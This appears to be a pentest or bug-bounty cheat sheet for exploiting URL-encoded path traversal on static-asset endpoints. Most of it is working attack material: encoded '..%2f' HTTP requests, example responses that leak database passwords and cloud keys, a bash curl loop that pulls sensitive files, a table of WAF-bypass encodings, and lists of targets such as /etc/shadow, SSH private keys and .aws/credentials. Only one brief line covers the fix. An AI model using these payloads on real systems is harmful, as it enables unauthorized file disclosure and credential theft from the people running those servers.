# URL-Encoded Path Traversal via Static Asset Endpoints

## Overview

Apps serving static assets via backend route (`/assets/onboarding/`) vulnerable to LFI when server resolves URL-encoded traversal. Append `..%2f` → escape directory → read arbitrary files. Effective against Python servers (`__init__.py` predictable). Applies to any platform decoding percent-encoding before path resolution.

## Indicators of Vulnerability

- Static routes concatenating user path with base dir (`/assets/<filename>`, `/static/<path>`, `/media/<resource>`)
- Server returns file contents for traversal — esp. `%2f` instead of literal `/`
- App lacks path normalization before disk access
- WAF checks raw (pre-decode) URL only → encoded variants pass
- Differential response: `../` blocked, `..%2f` allowed

## Exploitation Methodology

1. ID static asset route: `/assets/`, `/static/`, `/media/`, `/files/`
2. Confirm baseline 200 OK.
3. Determine depth — count base path components → estimate `../` steps. Overshoot safe (OS stops at `/`).
4. Inject URL-encoded traversal:

   ```http
   GET /assets/onboarding//..%2f..%2f..%2f..%2f..%2f..%2f__init__.py HTTP/1.1
   Host: target.example.com
   # //  — double slash; some parsers normalize, bypassing path checks
   # ..%2f (x6) — walks six dirs up from asset root
   # __init__.py — confirms Python stack
   ```

5. Verify file content (source/raw content not 404/error = confirmed).
6. Escalate: env vars, configs, DB creds, cloud creds, source.
7. Try encoding variants — different variants bypass different WAF rules.

## Example Requests and Responses

```http
GET /assets/onboarding/logo.png HTTP/1.1
Host: target.example.com
```

```http
HTTP/1.1 200 OK
Content-Type: image/png
```

```http
GET /assets/onboarding//..%2f..%2f..%2f..%2f..%2f..%2f__init__.py HTTP/1.1
Host: target.example.com
```

```http
HTTP/1.1 200 OK
Content-Type: text/plain

import os
from flask import Flask
app = Flask(__name__)
```

```http
GET /assets/onboarding//..%2f..%2f..%2f..%2f..%2f..%2fproc/self/environ HTTP/1.1
Host: target.example.com
```

```http
HTTP/1.1 200 OK

DATABASE_URL=postgres://app:s3cr3t@db.internal/prod\0SECRET_KEY=abc123\0AWS_ACCESS_KEY_ID=AKIA...
```

```http
GET /assets/onboarding//..%2f..%2f..%2f..%2f..%2f..%2f.env HTTP/1.1
Host: target.example.com
```

```http
HTTP/1.1 200 OK

DB_PASSWORD=hunter2
STRIPE_SECRET_KEY=sk_live_...
REDIS_URL=redis://:password@redis.internal:6379
```

## Validation and Impact

**CONFIRM:**
```http
GET /assets/onboarding//..%2f..%2f..%2f..%2f..%2f..%2fetc/passwd HTTP/1.1
Host: target.example.com
```
`root:x:0:0:root:/root:/bin/bash` confirms Linux LFI.

Windows:
```http
GET /assets/static//..%5c..%5c..%5c..%5cwindows/win.ini HTTP/1.1
Host: target.example.com
```

**EXPLOIT:**
```http
GET /assets/onboarding//..%2f..%2f..%2f..%2f..%2f..%2fproc/self/environ HTTP/1.1
GET /assets/onboarding//..%2f..%2f..%2f..%2f..%2f..%2f.env HTTP/1.1
GET /assets/onboarding//..%2f..%2f..%2f..%2f..%2f..%2fapp/config/database.yml HTTP/1.1
```

**POC:**
```bash
TARGET="https://target.example.com"
BASE="/assets/onboarding//..%2f..%2f..%2f..%2f..%2f..%2f"

for FILE in \
  "etc/passwd" \
  "proc/self/environ" \
  ".env" \
  "app.py" \
  "__init__.py" \
  "requirements.txt" \
  "config/database.yml" \
  "application.properties" \
  "config.yaml"; \
do
  echo "=== $FILE ===" && curl -s "${TARGET}${BASE}${FILE}"
done
```

## Encoding Variants

| Payload | Encoding | Notes |
|---------|----------|-------|
| `..%2f` | Single URL encode `/` | Most common |
| `..%252f` | Double URL encode | Bypasses single-pass decode + filter |
| `..%c0%af` | Overlong UTF-8 (U+002F) | Older Java/.NET |
| `..%ef%bc%8f` | Fullwidth solidus U+FF0F | Unicode normalization frameworks |
| `....//` | Doubled dots + slash | Bypasses single-strip filters |
| `..%5c` | URL-encoded `\` | Windows/IIS |
| `..%5c..%5c` | Backslash chain | Windows multi-level |
| `.%2e/` | One dot encoded | Bypasses literal `..` checks |
| `%2e%2e/` | Both dots encoded | String-level `..` bypass |
| `%2e%2e%2f` | Full encoding | All chars |

### Platform-Specific Target Files

**Linux / Python:**
```
../../../../../../etc/passwd
../../../../../../proc/self/environ
../../../../../../proc/self/cmdline
../../../../../../__init__.py
../../../../../../app.py
../../../../../../wsgi.py
../../../../../../requirements.txt
../../../../../../.env
../../../../../../etc/shadow
../../../../../../home/<user>/.ssh/id_rsa
```

**Windows / IIS:**
```
..%5c..%5c..%5c..%5cwindows\win.ini
..%5c..%5c..%5cweb.config
..%5c..%5c..%5cinetpub\wwwroot\web.config
..%5c..%5c..%5csystem32\drivers\etc\hosts
..%5c..%5c..%5cUsers\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

**Generic configs:**
```
../../../../../../.env
../../../../../../config.yaml
../../../../../../config.json
../../../../../../application.properties
../../../../../../config/database.yml
../../../../../../settings.py
../../../../../../wp-config.php
../../../../../../config/config.php
../../../../../../.git/config
../../../../../../.aws/credentials
../../../../../../.docker/config.json
```

## Key Takeaways

- Server decodes `%2f`/`%5c` after validation/WAF → traversal effective at file access. Fix: canonicalize first, then validate.
- Routes accepting user-controlled filename returning content: static endpoints, downloads, doc previews, template loaders, log viewers.
- Severity: P3 standalone. P1 if exposes creds (DB passwords, cloud keys, private keys).
- Variants: IIS double-decode (`%252f`), Java overlong UTF-8 (`%c0%af`), Windows backslash (`%5c`), Unicode (`%ef%bc%8f`), filter-strip (`....//`).
- Python: source adjacent to web root. `__init__.py`, `app.py`, `wsgi.py`, `requirements.txt` predictable.
